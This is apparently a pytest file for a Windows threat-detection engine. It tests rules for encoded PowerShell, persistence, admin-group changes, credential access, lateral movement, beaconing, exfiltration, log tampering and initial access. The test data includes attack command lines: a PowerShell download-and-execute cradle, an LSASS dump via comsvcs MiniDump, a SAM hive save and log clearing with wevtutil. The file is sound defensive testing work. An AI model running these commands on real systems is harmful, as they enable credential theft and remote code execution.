"""Each detection rule: positive cases AND benign look-alikes. Pure in-memory (no DB)."""
import base64

from app.detection.rules.execution_persistence import decode_ps_base64

from .helpers import E, run_rule

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
B64 = base64.b64encode("Write-Output 'hello demo'".encode("utf-16-le")).decode()


# ------------------------------------------------------------------ R001 PowerShell
def test_r001_encoded_powershell_fires_and_decodes_without_executing():
    f = run_rule("R001", [E(0, process_path=PS, command_line=f"powershell.exe -NoP -W Hidden -Enc {B64}", process_id=10, parent_process_path=r"C:\x\a.exe")])
    assert len(f) == 1 and f[0].confidence == "high" and f[0].technique == "T1059.001"
    assert any("Write-Output 'hello demo'" in n and "never executed" in n for n in f[0].notes)


def test_r001_two_strong_indicators_without_encoding_is_medium():
    f = run_rule("R001", [E(0, process_path=PS, command_line="powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x/a')")])
    assert len(f) == 1 and f[0].confidence == "medium"


def test_r001_benign_lookalikes_do_not_fire():
    benign = [
        "powershell.exe -NoProfile -Command Get-Date",
        "powershell.exe -ExecutionPolicy Bypass -File C:\\IT\\inventory.ps1",   # one strong indicator only
        "powershell.exe -Command \"Get-Service | Where Status -eq Running\"",
        "powershell.exe -e short",                                              # too short to be base64 payload
    ]
    assert run_rule("R001", [E(i, process_path=PS, command_line=c) for i, c in enumerate(benign)]) == []


def test_decode_helper_rejects_binary_garbage():
    assert decode_ps_base64(base64.b64encode(bytes(range(200, 256)) * 3).decode()) is None
    assert decode_ps_base64(B64) == "Write-Output 'hello demo'"


# ------------------------------------------------------------------ R002 persistence
def test_r002_schtasks_create_in_user_writable_path_is_high_and_merges_with_4698():
    cmd = 'schtasks /create /tn "WindowsUpdateCheck" /tr "C:\\Users\\jdoe\\AppData\\Local\\Temp\\a.exe" /sc minute /mo 15'
    f = run_rule("R002", [E(0, process_path=r"C:\Windows\System32\schtasks.exe", command_line=cmd, process_id=1),
                          E(1, type="scheduled_task", extra={"task_name": "\\WindowsUpdateCheck"})])
    assert len(f) == 1 and f[0].severity == "high" and len(f[0].evidence_event_ids) == 2  # merged by task name


def test_r002_run_key_and_service():
    f = run_rule("R002", [E(0, type="registry_set", registry_key=r"HKU\S-1\Software\Microsoft\Windows\CurrentVersion\Run\Updater", extra={"details": r"C:\Users\x\AppData\a.exe"}),
                          E(1, type="service_install", extra={"service_name": "EvilSvc", "service_path": r"C:\ProgramData\e.exe"})])
    assert {x.technique for x in f} == {"T1547.001", "T1543.003"}


def test_r002_benign_lookalikes():
    f = run_rule("R002", [E(0, process_path=r"C:\Windows\System32\schtasks.exe", command_line="schtasks /query /fo LIST"),
                          E(1, type="registry_set", registry_key=r"HKLM\SOFTWARE\Vendor\Settings\Mode"),
                          E(2, type="service_install", extra={"service_name": "PSEXESVC", "service_path": r"%SystemRoot%\PSEXESVC.exe"})])  # belongs to R005
    assert f == []


# ------------------------------------------------------------------ R003 local admin
def test_r003_admin_group_add():
    f = run_rule("R003", [E(0, type="group_change", extra={"group_name": "Administrators", "member": "tempadmin", "actor": "bob"})])
    assert len(f) == 1 and "tempadmin" in f[0].title
    f = run_rule("R003", [E(0, command_line="net localgroup administrators evil /add", process_path=r"C:\Windows\System32\net.exe")])
    assert len(f) == 1


def test_r003_other_groups_do_not_fire():
    assert run_rule("R003", [E(0, type="group_change", extra={"group_name": "Remote Desktop Users", "member": "x"}),
                             E(1, command_line="net localgroup users", process_path=r"C:\Windows\System32\net.exe")]) == []


# ------------------------------------------------------------------ R004 credential access
def test_r004_lsass_access_and_dump_commands():
    f = run_rule("R004", [E(0, type="process_access", process_path=r"C:\Temp\inv.exe", process_id=9, target_image=r"C:\Windows\System32\lsass.exe", extra={"granted_access": "0x1010"})])
    assert len(f) == 1 and f[0].severity == "critical"
    f = run_rule("R004", [E(0, command_line="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 C:\\t\\l.dmp full", process_path=r"C:\Windows\System32\rundll32.exe"),
                          E(1, command_line="reg save HKLM\\SAM C:\\t\\sam.hive", process_path=r"C:\Windows\System32\reg.exe")])
    assert len(f) == 2 and {x.technique for x in f} == {"T1003.001", "T1003.002"}


def test_r004_benign_lookalikes():
    assert run_rule("R004", [
        E(0, type="process_access", process_path=r"C:\Program Files\Windows Defender\MsMpEng.exe", target_image=r"C:\Windows\System32\lsass.exe", extra={"granted_access": "0x1010"}),  # AV allow-list
        E(1, type="process_access", process_path=r"C:\Temp\tool.exe", target_image=r"C:\Windows\System32\lsass.exe", extra={"granted_access": "0x0400"}),                           # harmless mask
        E(2, type="process_access", process_path=r"C:\Temp\tool.exe", target_image=r"C:\Windows\notepad.exe", extra={"granted_access": "0x1fffff"}),                                # not LSASS
        E(3, command_line="reg save HKCU\\Software\\App C:\\t\\a.hive", process_path=r"C:\Windows\System32\reg.exe"),
    ]) == []


# ------------------------------------------------------------------ R005 lateral movement
def test_r005_wmi_winrm_service_and_logon_burst():
    evs = [E(0, process_path=r"C:\Windows\System32\cmd.exe", parent_process_path=r"C:\Windows\System32\wbem\WmiPrvSE.exe", command_line="cmd.exe /c whoami"),
           E(1, process_path=r"C:\Windows\System32\powershell.exe", parent_process_path=r"C:\Windows\System32\wsmprovhost.exe", command_line="powershell"),
           E(2, type="service_install", extra={"service_name": "PSEXESVC", "service_path": r"%SystemRoot%\PSEXESVC.exe"})]
    evs += [E(10 + i, type="logon", src_ip="10.0.0.9", extra={"logon_type": 3}) for i in range(12)]
    f = run_rule("R005", evs)
    assert {x.technique for x in f} == {"T1047", "T1021.006", "T1569.002", "T1021.002"}


def test_r005_benign_lookalikes():
    evs = [E(0, process_path=r"C:\Windows\System32\cmd.exe", parent_process_path=r"C:\Windows\System32\services.exe", command_line="cmd /c echo ok"),
           E(1, type="service_install", extra={"service_name": "Spooler", "service_path": r"C:\Windows\System32\spoolsv.exe"})]
    evs += [E(10 + i, type="logon", src_ip="10.0.0.9", extra={"logon_type": 3}) for i in range(4)]              # below burst threshold
    evs += [E(10 + 100 * i, type="logon", src_ip="10.0.0.7", extra={"logon_type": 3}) for i in range(15)]       # many, but spread out
    assert run_rule("R005", evs) == []


# ------------------------------------------------------------------ R006 beaconing
def _conns(n, gap, jitter=0.0, ip="203.0.113.50", proc=r"C:\x\a.exe", **kw):
    import random
    rng = random.Random(1)
    t, out = 0.0, []
    for _ in range(n):
        out.append(E(t, type="network_connect", process_path=proc, dst_ip=ip, dst_port=443, process_id=7, **kw))
        t += gap * (1 + rng.uniform(-jitter, jitter))
    return out


def test_r006_regular_beacon_fires():
    f = run_rule("R006", _conns(10, 60, jitter=0.05))
    assert len(f) == 1 and f[0].entities["connections"] == 10 and f[0].confidence == "high"


def test_r006_benign_lookalikes():
    assert run_rule("R006", _conns(10, 60, jitter=0.9)) == []                        # human-like random intervals
    assert run_rule("R006", _conns(10, 60, ip="10.1.2.3")) == []                     # internal destination
    assert run_rule("R006", _conns(4, 60)) == []                                     # too few connections
    assert run_rule("R006", _conns(10, 60, ip="203.0.113.50"), treat_documentation_ips_as_external=False) == []  # config toggle
    assert run_rule("R006", _conns(10, 5000)) == []                                  # interval outside beacon range


# ------------------------------------------------------------------ R007 exfiltration
def test_r007_archive_then_outbound_fires():
    f = run_rule("R007", [E(0, type="file_create", process_path=r"C:\Program Files\7-Zip\7z.exe", file_path=r"C:\Users\a\q3.7z"),
                          E(60, type="network_connect", process_path=r"C:\Windows\System32\curl.exe", dst_ip="203.0.113.77", dst_port=443)])
    assert len(f) == 1 and f[0].technique.startswith("T1560")
    f = run_rule("R007", [E(0, command_line=r"7z.exe a -p C:\Users\a\x.7z C:\Finance\*", process_path=r"C:\Program Files\7-Zip\7z.exe"),
                          E(30, type="network_connect", process_path=r"C:\x\up.exe", dst_ip="203.0.113.77", dst_port=443)])
    assert len(f) == 1


def test_r007_benign_lookalikes():
    out = E(60, type="network_connect", process_path=r"C:\x\up.exe", dst_ip="203.0.113.77", dst_port=443)
    assert run_rule("R007", [E(0, type="file_create", process_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe", file_path=r"C:\Users\a\Downloads\x.zip"), out]) == []  # download
    assert run_rule("R007", [E(0, type="file_create", process_path=r"C:\7z.exe", file_path=r"C:\a\b.zip")]) == []                                                            # no outbound
    late = E(5000, type="network_connect", process_path=r"C:\x\up.exe", dst_ip="203.0.113.77", dst_port=443)
    assert run_rule("R007", [E(0, type="file_create", process_path=r"C:\7z.exe", file_path=r"C:\a\b.zip"), late]) == []                                                       # outside window
    internal = E(10, type="network_connect", process_path=r"C:\x\up.exe", dst_ip="10.0.0.5", dst_port=445)
    assert run_rule("R007", [E(0, type="file_create", process_path=r"C:\7z.exe", file_path=r"C:\a\b.zip"), internal]) == []                                                   # internal copy


# ------------------------------------------------------------------ R008 defense impairment
def test_r008_log_clearing_and_time_change():
    f = run_rule("R008", [E(0, type="log_cleared", event_code=1102),
                          E(1, command_line="wevtutil.exe cl Security", process_path=r"C:\Windows\System32\wevtutil.exe"),
                          E(2, type="time_change", process_path=r"C:\Temp\tool.exe", extra={"previous_time": "a", "new_time": "b"})])
    assert len(f) == 3 and {x.technique for x in f} == {"T1070.001", "T1070.006"}


def test_r008_timestamp_regression_in_file():
    evs = [E(i * 10, type="other", process_id=i) for i in range(30)]
    evs[15]["timestamp"] = E(-5000)["timestamp"]  # one record jumps far back
    f = run_rule("R008", evs)
    assert len(f) == 1 and "backwards" in f[0].title and f[0].confidence == "low"


def test_r008_benign_lookalikes():
    ordered = [E(i * 10, type="other") for i in range(30)]
    assert run_rule("R008", ordered) == []
    assert run_rule("R008", list(reversed(ordered))) == []                                    # newest-first export is not tampering
    assert run_rule("R008", [E(0, type="time_change", process_path=r"C:\Windows\System32\svchost.exe", extra={})]) == []
    assert run_rule("R008", [E(0, command_line="wevtutil.exe qe Security /c:5", process_path=r"C:\Windows\System32\wevtutil.exe")]) == []


# ------------------------------------------------------------------ R009 initial access
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
DROP = r"C:\Users\a\Downloads\invoice.zip"
RUN = r"C:\Users\a\AppData\Local\Temp\Temp1_invoice.zip\invoice.exe"


def test_r009_download_then_execute_fires_with_extraction_step():
    f = run_rule("R009", [E(0, type="file_create", process_path=CHROME, file_path=DROP),
                          E(30, type="file_create", process_path=r"C:\Windows\explorer.exe", file_path=RUN),
                          E(40, process_path=RUN, process_id=5, parent_process_path=r"C:\Windows\explorer.exe")])
    assert len(f) == 1 and len(f[0].evidence_event_ids) == 3 and f[0].tactic == "Initial Access"


def test_r009_office_spawning_shell():
    f = run_rule("R009", [E(0, process_path=r"C:\Windows\System32\cmd.exe", parent_process_path=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", command_line="cmd /c calc")])
    assert len(f) == 1 and f[0].technique == "T1566.001"


def test_r009_benign_lookalikes():
    assert run_rule("R009", [E(0, type="file_create", process_path=CHROME, file_path=DROP)]) == []                                        # downloaded, never run
    assert run_rule("R009", [E(0, type="file_create", process_path=CHROME, file_path=r"C:\Users\a\Downloads\report.pdf"),
                             E(10, process_path=r"C:\Users\a\AppData\Local\Temp\report.exe", process_id=2)]) == []                         # pdf is not a risky type
    assert run_rule("R009", [E(0, type="file_create", process_path=CHROME, file_path=DROP),
                             E(99999, process_path=RUN, process_id=2)]) == []                                                              # executed far outside the window
    assert run_rule("R009", [E(0, type="file_create", process_path=r"C:\Windows\explorer.exe", file_path=DROP),
                             E(10, process_path=RUN, process_id=2)]) == []                                                                 # not dropped by browser/mail
    assert run_rule("R009", [E(0, process_path=r"C:\Windows\System32\cmd.exe", parent_process_path=r"C:\Windows\explorer.exe")]) == []
